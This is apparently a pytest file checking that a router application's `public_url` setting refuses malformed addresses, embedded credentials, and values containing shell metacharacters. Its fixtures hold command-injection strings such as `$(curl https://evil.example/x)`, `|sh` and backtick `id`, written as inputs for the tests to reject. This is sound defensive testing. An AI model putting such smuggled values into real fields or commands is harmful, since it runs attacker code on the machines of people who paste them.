"""#780: `public_url` is validated as an address, because two artifacts are built from it.

The setting accepts any string. `_coerce` stripped it and treated blank as unset, so `banana`, `5`,
`{"a": 1}` and `http://` all stored, and `urlparse` on them yields no scheme and no netloc rather than
raising. What that produces downstream, measured before the fix — each `PUT` answering `200`:

| Sent | Stored | Generated tunnel address |
|---|---|---|
| `"banana"` | `"banana"` | `ws:///tunnel` |
| `"not a url"` | `"not a url"` | `ws:///tunnel` |
| `"http://"` | `"http://"` | `ws:///tunnel` |
| `"//host"` | `"//host"` | `ws:///tunnel` |
| `5` | `"5"` | `ws:///tunnel` |
| `{"a": 1}` | `"{'a': 1}"` | `ws:///tunnel` |
| `"https://router.example"` | `"https://router.example"` | `wss://router.example/tunnel` |

`command.py::tunnel_ws_url` is the address a tunnel agent's `ROUTER_URL` dials, and it is also in the
Docker command `GET /servers/{id}/connect-instructions` returns (#62); `admin/snippets.py` uses the same
value as the base URL of every client snippet on the Keys page (#123). So the failure appears far from
the typo: the agent never connects, and the snippets tell clients to call a host that does not exist.

The rule implemented is the narrow one: a value that cannot name an address is refused, and a value that
names one is accepted even with a path or trailing slash, because the consumers already use only the
scheme and the netloc and refusing the rest would break a working deployment. `validate_notify_url`
(#325) is the precedent in the same function — same shape of refusal, and the same rule about userinfo.
"""
from __future__ import annotations

import asyncio
import os

import pytest
from fastapi.testclient import TestClient
from sqlmodel import select

from buncha_ai import models
from buncha_ai.command import tunnel_ws_url, tunnel_ws_url_with_source
from buncha_ai.config import Settings, get_settings
from buncha_ai.db import get_engine, get_session_factory
from buncha_ai.main import app
from buncha_ai.models import Setting, User
from buncha_ai.security import hash_password
from buncha_ai.settings_runtime import reset_runtime_settings, validate_public_url

ADMIN_USER = os.environ["BUNCHA_AI_BOOTSTRAP_ADMIN_USERNAME"]
ADMIN_PASS = os.environ["BUNCHA_AI_BOOTSTRAP_ADMIN_PASSWORD"]

NOT_AN_ADDRESS = ["banana", "not a url", "http://", "//host", "http:///x", "ws://router.example",
                  "javascript:alert(1)", 5, {"a": 1}, [1], "ftp://router.example", "router.example:8000"]
ADDRESSES = ["https://router.example", "http://router.example:8000", "https://router.example/",
             "https://router.example/base", "HTTPS://Router.Example", "  https://a.b  ",
             "https://10.0.0.5:8443", "https://[::1]:8000"]

# #1008: values that *name an address* and are still not safe to print. Each one passes the
# scheme/host rule and used to store with `HTTP 200`.
SHELL_UNSAFE_ADDRESSES = [
    "http://router.example/a b",
    "http://router.example/$(curl https://evil.example/x)",
    "http://router.example/x;ls",
    "http://router.example/`id`",
    'http://router.example/"x',
    "http://router.example/x|sh",
    "http://router.example/x&&y",
]


@pytest.fixture(autouse=True)
def _settings_at_env_defaults():
    asyncio.run(reset_runtime_settings())
    yield
    asyncio.run(reset_runtime_settings())


def _ensure_admin() -> None:
    async def _go() -> None:
        async with get_engine().begin() as conn:
            await conn.run_sync(models.SQLModel.metadata.create_all)
        async with get_session_factory()() as session:
            admin = (await session.exec(select(User).where(User.username == ADMIN_USER))).first()
            if admin is None:
                session.add(User(username=ADMIN_USER, password_hash=hash_password(ADMIN_PASS),
                                 is_admin=True))
                await session.commit()

    asyncio.run(_go())


def _client() -> TestClient:
    _ensure_admin()
    client = TestClient(app)
    client.get("/login")
    r = client.post("/login", data={"username": ADMIN_USER, "password": ADMIN_PASS,
                                    "csrf_token": client.cookies.get("lr_csrf")},
                    follow_redirects=False)
    assert r.status_code == 303
    return client


def _csrf(client: TestClient) -> str:
    client.get("/login")
    return client.cookies.get("lr_csrf") or ""


def _stored() -> object:
    async def _go() -> object:
        async with get_session_factory()() as session:
            row = await session.get(Setting, "public_url")
            return None if row is None else row.value_json

    return asyncio.run(_go())


# --------------------------------------------------------------------------- the refusal
@pytest.mark.parametrize("value", NOT_AN_ADDRESS)
def test_a_value_that_names_no_address_is_refused(value: object):
    """`banana` used to store with `HTTP 200` and make every tunnel address `ws:///tunnel`."""
    with _client() as client:
        r = client.put("/admin/api/v1/settings", json={"public_url": value})
        assert r.status_code == 422, f"HTTP {r.status_code}: {value!r} was accepted"
        detail = r.json()["detail"]
        assert "public_url" in detail, detail
        assert _stored() is None, f"refused, and yet the row says {_stored()!r}"
        assert get_settings().public_url is None


def test_a_refused_public_url_leaves_the_generated_address_alone():
    """The witness that matters: what an agent would actually dial.

    The setting's own value is only interesting because two artifacts are built from it — the tunnel
    agent's `ROUTER_URL` (#10.3) and the client snippets (#123).
    """
    with _client() as client:
        assert client.put("/admin/api/v1/settings",
                          json={"public_url": "https://router.example"}).status_code == 200
        before = tunnel_ws_url(get_settings())
        assert before == "wss://router.example/tunnel"
        for value in ("banana", 5, "//host"):
            assert client.put("/admin/api/v1/settings", json={"public_url": value}).status_code == 422
        assert tunnel_ws_url(get_settings()) == before, "a refusal changed what an agent would dial"


def test_a_credential_inside_the_url_is_refused():
    """`https://user:pw@host` used to store verbatim: a password in a settings row, in the exported
    document, and in every snippet the Keys page prints. #325 refuses userinfo in a URL setting, and
    `logging_config.redact_url` (#274) exists to keep it out of the log — the same rule, this door."""
    with _client() as client:
        r = client.put("/admin/api/v1/settings",
                       json={"public_url": "https://user:pw@router.example"})
        assert r.status_code == 422, r.text[:200]
        assert "userinfo" in r.json()["detail"]
        assert _stored() is None
        assert "pw" not in client.get("/admin/api/v1/settings").text


def test_a_bad_public_url_is_not_put_in_a_client_facing_artifact():
    """The snippet page and the connect-instructions read must both refuse to print nothing's host."""
    with _client() as client:
        server = client.post("/admin/api/v1/servers", json={
            "name": "public-url-probe", "connect_mode": "direct",
            "engine_url": "http://127.0.0.1:9/v1"})
        server_id = server.json()["id"]
        assert client.put("/admin/api/v1/settings",
                          json={"public_url": "https://router.example"}).status_code == 200
        instructions = client.get(f"/admin/api/v1/servers/{server_id}/connect-instructions")
        assert instructions.json()["router_url"] == "wss://router.example/tunnel"


@pytest.mark.parametrize("value", ADDRESSES)
def test_a_value_that_names_an_address_is_still_accepted(value: object):
    """Nothing that worked before stops working: a path, a port, an IP literal, mixed case, spaces."""
    with _client() as client:
        r = client.put("/admin/api/v1/settings", json={"public_url": value})
        assert r.status_code == 200, r.text[:200]
        assert get_settings().public_url == value.strip()


def test_blank_still_means_derive_from_the_request():
    """Blank is the operator saying "use the address I browse as" (#10.3), not an invalid address."""
    with _client() as client:
        assert client.put("/admin/api/v1/settings",
                          json={"public_url": "https://router.example"}).status_code == 200
        assert client.put("/admin/api/v1/settings", json={"public_url": ""}).status_code == 200
        assert get_settings().public_url is None
        # The blank save leaves a `null` row (the page's own rule, #372) rather than deleting it —
        # what matters is that it is not an override: `test_blank_public_url_follows_env_default`
        # checks the same thing from the effective/override maps.
        assert _stored() in (None, "null")
        # With nothing set and no request to read, the fallback is the local listener.
        assert tunnel_ws_url(Settings(), None).startswith("ws://localhost:")


def test_the_settings_page_flashes_rather_than_saving_a_non_address():
    """The page posts a plain text box, so an operator can type anything into it (#745's rule)."""
    with _client() as client:
        r = client.post("/settings", data={"csrf_token": _csrf(client),
                                           "public_url": "banana"}, follow_redirects=False)
        assert r.status_code == 303, f"HTTP {r.status_code}: the page got a body, not a flash"
        assert r.headers["location"] == "/settings"
        assert "Invalid value for public_url" in client.get("/settings").text
        assert _stored() is None


def test_a_config_document_row_that_names_no_address_is_left_alone():
    """The import door shares the cast, and a bad row must not brick the first-boot seed (#658)."""
    with _client() as client:
        assert client.put("/admin/api/v1/settings",
                          json={"public_url": "https://router.example"}).status_code == 200
        r = client.post("/admin/api/v1/config", json={"settings": {"public_url": "banana"}})
        assert r.status_code == 200
        assert r.json()["settings"] == 0
        assert get_settings().public_url == "https://router.example"


def test_a_stored_non_address_does_not_stop_the_router_loading():
    """A row the previous build accepted is skipped with a warning at boot, not a startup failure, and
    it does not stay live: the field falls back to its environment value."""
    async def store(raw: str) -> None:
        async with get_session_factory()() as session:
            row = await session.get(Setting, "public_url")
            if row is None:
                row = Setting(key="public_url", value_json=raw)
            else:
                row.value_json = raw
            session.add(row)
            await session.commit()

    from buncha_ai.settings_runtime import load_runtime_settings

    asyncio.run(store('"banana"'))
    applied = asyncio.run(load_runtime_settings())
    assert "public_url" not in applied, "a row this build cannot read was applied anyway"
    assert get_settings().public_url is None


# --------------------------------------------------------------------------- #1008: printed as an argument
@pytest.mark.parametrize("value", SHELL_UNSAFE_ADDRESSES)
def test_an_address_that_would_split_a_pasted_command_is_refused(value: object):
    """Names an address, and still refused: this value is printed as an argument, not only parsed.

    Every one of these passed #780's scheme-and-host rule and stored with `HTTP 200`. The Claude Code
    card on the Keys page writes `export ANTHROPIC_BASE_URL=<public_url>` with nothing around the value
    (#952), so `…/$(curl https://evil.example/x)` is an assignment plus a command — and the reader who
    pastes it is whoever owns a key, not the administrator who typed it. Refusing the write is what
    keeps the value out of that card, the config export and the Settings page alike, because all three
    read the one stored row.
    """
    with _client() as client:
        r = client.put("/admin/api/v1/settings", json={"public_url": value})
        assert r.status_code == 422, f"HTTP {r.status_code}: {value!r} was accepted"
        detail = r.json()["detail"]
        assert "public_url" in detail, detail
        assert "shell metacharacters" in detail, detail
        assert _stored() is None, f"refused, and yet the row says {_stored()!r}"
        assert get_settings().public_url is None


def test_the_write_door_and_the_snippet_door_refuse_the_same_characters():
    """One set, two doors (#951 and #952 decided it, #1008 closes the third).

    `validate_public_url` and `snippets._checked_base` both read `proxy/ssrf.URL_SHELL_UNSAFE`. If they
    ever name different sets, a value can store and then be silently unusable on the page — the shape
    #952 left behind, where the setting said one thing and the card refused to print it.
    """
    from buncha_ai.admin.snippets import validated_base_override
    from buncha_ai.proxy.ssrf import URL_SHELL_UNSAFE

    payload = "https://router.example/$(curl https://evil.example/x)"
    with pytest.raises(ValueError, match="shell metacharacters"):
        validate_public_url(payload)
    with pytest.raises(ValueError, match="shell metacharacters"):
        validated_base_override(payload, allowed_netloc="router.example")
    for value in [*ADDRESSES, "https://router.example/base/v1", "https://router.example/a-b_c~d"]:
        assert URL_SHELL_UNSAFE.search(value.strip()) is None, f"{value!r} is not a printable base"
        assert validate_public_url(value) == value.strip()


def test_the_settings_page_flashes_rather_than_saving_a_paste_breaker():
    """The page posts the same plain text box, so the same refusal has to reach it (#745's rule)."""
    with _client() as client:
        r = client.post("/settings", data={"csrf_token": _csrf(client),
                                           "public_url": "http://router.example/`id`"},
                        follow_redirects=False)
        assert r.status_code == 303, f"HTTP {r.status_code}: the page got a body, not a flash"
        assert "Invalid value for public_url" in client.get("/settings").text
        assert _stored() is None


def test_a_legitimate_base_path_still_round_trips_through_the_config_export():
    """The narrow rule must not narrow the door that carries a working deployment's base path."""
    base = "https://router.example/proxy/v1"
    with _client() as client:
        assert client.put("/admin/api/v1/settings", json={"public_url": base}).status_code == 200
        exported = client.get("/admin/api/v1/config").json()
        assert exported["settings"]["public_url"] == base
        assert client.put("/admin/api/v1/settings", json={"public_url": ""}).status_code == 200
        assert client.post("/admin/api/v1/config", json={"settings": exported["settings"]}).status_code == 200
        assert get_settings().public_url == base
        # The path survives the round trip but is not part of what the agent dials: `tunnel_ws_url`
        # takes the scheme and host only (#780), which is why a base path is accepted here at all.
        assert tunnel_ws_url(get_settings()) == "wss://router.example/tunnel"


def test_an_unusable_host_fallback_still_reports_derived_from_request():
    """#1080: the localhost fallback for an invalid Host came from the request path, not a setting."""
    from starlette.requests import Request

    settings = Settings(public_url="", port=8123)
    request = Request({
        "type": "http", "scheme": "http", "server": ("bad host name", 80), "path": "/",
        "headers": [],
    })
    url, derived = tunnel_ws_url_with_source(settings, request)
    assert url == "ws://localhost:8123/tunnel"
    assert derived is True


def test_a_config_document_cannot_bring_a_paste_breaking_address_onto_a_second_instance():
    """The bulk import shares the cast, so a document exported from one router cannot plant the
    value on another (#658's door). It skips the row with a count of 0 rather than failing the whole
    import, which is what the non-address case above already promises."""
    with _client() as client:
        assert client.put("/admin/api/v1/settings",
                          json={"public_url": "https://router.example"}).status_code == 200
        r = client.post("/admin/api/v1/config",
                        json={"settings": {"public_url": "http://router.example/$(curl evil.example/x)"}})
        assert r.status_code == 200
        assert r.json()["settings"] == 0
        assert get_settings().public_url == "https://router.example"
        assert _stored() == '"https://router.example"'


def test_connect_instructions_and_card_warn_when_router_url_is_derived_from_request():
    """#1004: blank public_url derives ROUTER_URL from Host; the card and API say so."""
    from buncha_ai.command import PUBLIC_URL_DERIVED_WARNING
    from buncha_ai.models import Server

    _ensure_admin()
    with TestClient(app) as client:
        client.get("/login")
        csrf = client.cookies.get("lr_csrf")
        login = client.post("/login", data={"username": ADMIN_USER, "password": ADMIN_PASS,
                                            "csrf_token": csrf}, follow_redirects=False)
        assert login.status_code == 303
        # A tunnel server created with public_url blank: both the HTML command card and the
        # connect-instructions read carry the warning.
        name = "warn-derived-" + os.urandom(3).hex()
        page = client.post("/servers", data={"name": name, "connect_mode": "tunnel",
                                             "csrf_token": csrf}, follow_redirects=False)
        assert page.status_code == 200
        assert PUBLIC_URL_DERIVED_WARNING in page.text

        async def _id() -> int:
            async with get_session_factory()() as session:
                row = (await session.exec(select(Server).where(Server.name == name))).first()
                return row.id

        sid = asyncio.run(_id())
        info = client.get(f"/admin/api/v1/servers/{sid}/connect-instructions").json()
        assert info["router_url_from_request"] is True
        assert info["router_url_warning"] == PUBLIC_URL_DERIVED_WARNING
        assert PUBLIC_URL_DERIVED_WARNING in info["note"]

        # A configured public_url is the operator's chosen address, so neither surface warns.
        assert client.put("/admin/api/v1/settings",
                          json={"public_url": "https://router.example"}).status_code == 200
        info2 = client.get(f"/admin/api/v1/servers/{sid}/connect-instructions").json()
        assert info2["router_url"] == "wss://router.example/tunnel"
        assert info2["router_url_from_request"] is False
        assert info2["router_url_warning"] is None
        assert PUBLIC_URL_DERIVED_WARNING not in info2["note"]
